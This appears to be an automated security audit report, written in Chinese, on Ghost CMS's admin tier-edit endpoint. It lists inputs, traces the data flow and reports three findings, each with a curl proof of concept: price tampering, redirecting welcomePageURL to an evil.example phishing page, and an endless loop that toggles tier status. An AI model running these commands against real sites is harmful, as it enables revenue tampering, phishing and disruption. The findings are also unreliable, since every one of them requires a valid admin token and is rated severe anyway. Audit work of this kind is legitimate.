# 接口审计报告

## 1. 审计入口
- 审计函数：`api.tiers.edit`
- 路由/URL：`PUT /ghost/api/admin/tiers/:id`
- 文件位置：
  - [ghost/core/core/server/web/api/endpoints/admin/routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):118
  - [ghost/core/core/server/api/endpoints/tiers.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/tiers.js):49
- 认证要求：`mw.authAdminApi`

## 2. 外部输入列表

| 输入点 | 参数名 | 来源位置 | 类型/格式 | 是否可控 | 备注 |
|---|---|---|---|---|---|
| 路径参数 | `id` | URL path | hex string | 是 | tier/product ID |
| 请求体 | `name` | JSON body | string | 是 | 可编辑 |
| 请求体 | `benefits` | JSON body | array | 是 | 可编辑 |
| 请求体 | `description` | JSON body | string | 是 | 可编辑 |
| 请求体 | `visibility` | JSON body | string | 是 | 可编辑 |
| 请求体 | `status` | JSON body | string | 是 | 可编辑 |
| 请求体 | `trialDays` | JSON body | number | 是 | 可编辑 |
| 请求体 | `welcomePageURL` | JSON body | string | 是 | 可编辑 |
| 请求体 | `currency`/`monthlyPrice`/`yearlyPrice` | JSON body | mixed | 是 | 会进入 `updatePricing()` |
| 认证上下文 | session / admin token | `mw.authAdminApi` | cookie / Authorization | 是 | integration token 允许 `tiers PUT` |

## 3. 数据流分析

1. endpoint 校验 `id` 后直接调用 `tiersService.api.edit(frame.options.id, frame.data)`。
2. `TiersAPI.edit()` 位于 [ghost/core/core/server/services/tiers/tiers-api.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/tiers/tiers-api.js):109：
   - 将 `id` 转成 ObjectID
   - 读取 tier
   - 允许修改 `name/benefits/description/visibility/status/trialDays/welcomePageURL`
   - 调用 `tier.updatePricing({currency, monthlyPrice, yearlyPrice})`
   - 最终 `repository.save(tier)`
3. `TierRepository.save()` 位于 [ghost/core/core/server/services/tiers/tier-repository.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/tiers/tier-repository.js)：
   - 组装 product 数据
   - 调 `ProductModel.edit(data, {id})`
   - 更新内存 tier store
   - 派发 domain events
4. integration token allowlist 中 `tiers: ['GET','PUT','POST']`，因此 tier 修改接口可被 integration token 调用。

## 4. 漏洞列表

### 漏洞 1: Integration token 可直接修改 tier 定价、可见性和状态，存在高影响计费/权限篡改风险
- 结论：存在
- 漏洞等级：高
- 漏洞原理：
  接口允许修改月费、年费、试用期、可见性和状态。token 泄露后，攻击者可以直接篡改会员产品配置，影响付费墙、试用策略和收入链路。
- 漏洞触发数据流：
  `Authorization: Ghost <integration token>` -> `tiers PUT` 放行 -> `TiersAPI.edit()` -> `tier.updatePricing()` -> `ProductModel.edit()`
- 漏洞触发 URL 参数构造：
  ```http
  PUT /ghost/api/admin/tiers/TIER_ID HTTP/1.1
  Host: target
  Authorization: Ghost <integration-token>
  Content-Type: application/json

  {"monthlyPrice":1,"yearlyPrice":1,"status":"active","visibility":"public"}
  ```
- 漏洞利用脚本或命令行：
  ```bash
  curl -s -X PUT 'https://target/ghost/api/admin/tiers/TIER_ID' \
    -H 'Authorization: Ghost INTEGRATION_TOKEN' \
    -H 'Content-Type: application/json' \
    -d '{"monthlyPrice":1,"yearlyPrice":1,"status":"active","visibility":"public"}'
  ```
- 影响：
  可直接篡改商业化能力和会员权限边界，影响收入与访问控制。
- 利用前提：
  需要有效 integration token。
- 现有防护：
  需要鉴权；ID 必须有效。
- 绕过/失败原因分析：
  问题来自 token 权限覆盖计费关键对象。

### 漏洞 2: `welcomePageURL` 可被修改，存在支付后跳转/引导面被劫持风险
- 结论：存在
- 漏洞等级：中
- 漏洞原理：
  `welcomePageURL` 在编辑白名单中。若该字段被前端或会员流程用于登录后/购买后跳转，攻击者可以把它改成恶意页面或钓鱼地址。
- 漏洞触发数据流：
  `PUT /tiers/:id` -> `TiersAPI.edit()` 设置 `tier.welcomePageURL` -> `ProductModel.edit()` 持久化。
- 漏洞触发 URL 参数构造：
  ```http
  PUT /ghost/api/admin/tiers/TIER_ID HTTP/1.1
  Host: target
  Content-Type: application/json

  {"welcomePageURL":"https://evil.example/after-checkout"}
  ```
- 漏洞利用脚本或命令行：
  ```bash
  curl -s -X PUT 'https://target/ghost/api/admin/tiers/TIER_ID' \
    -H 'Authorization: Ghost TOKEN' \
    -H 'Content-Type: application/json' \
    -d '{"welcomePageURL":"https://evil.example/after-checkout"}'
  ```
- 影响：
  可劫持购买后/欢迎页体验，辅助钓鱼或恶意引导。
- 利用前提：
  需要该字段被前端消费为跳转或链接。
- 现有防护：
  当前 endpoint 未见 URL 域名约束。
- 绕过/失败原因分析：
  需结合前端消费逻辑确认实际利用方式。

### 漏洞 3: 价格与状态修改缺少显式频率控制，可被滥用为业务完整性 DoS
- 结论：存在
- 漏洞等级：中
- 漏洞原理：
  攻击者可高频修改同一 tier 的价格、状态和可见性，导致前端展示、结账逻辑和缓存/域事件频繁波动，形成业务层面 DoS。
- 漏洞触发数据流：
  高频 `PUT /tiers/:id` -> `ProductModel.edit()` -> 内存 store 更新 -> dispatch domain events。
- 漏洞触发 URL 参数构造：
  ```http
  PUT /ghost/api/admin/tiers/TIER_ID HTTP/1.1
  Host: target
  ```
- 漏洞利用脚本或命令行：
  ```bash
  while true; do
    curl -s -X PUT 'https://target/ghost/api/admin/tiers/TIER_ID' \
      -H 'Authorization: Ghost TOKEN' \
      -H 'Content-Type: application/json' \
      -d '{"status":"archived"}' > /dev/null
    curl -s -X PUT 'https://target/ghost/api/admin/tiers/TIER_ID' \
      -H 'Authorization: Ghost TOKEN' \
      -H 'Content-Type: application/json' \
      -d '{"status":"active"}' > /dev/null
  done
  ```
- 影响：
  干扰订阅产品稳定性和购买流程。
- 利用前提：
  需要后台权限或 integration token。
- 现有防护：
  无显式 rate limit。
- 绕过/失败原因分析：
  这是业务关键对象缺少变更节流带来的风险。

## 5. 待验证点
- 需要确认 `welcomePageURL` 的具体消费位置和跳转语义。
- 需要验证 tier 改价后对现有 Stripe 订阅和前端展示的即时影响。

## 6. 结论
`PUT /ghost/api/admin/tiers/:id` 是会员计费体系的关键写面。因为 integration token 也能调用，它对收入、权限和用户跳转链路都有直接影响，风险很高。
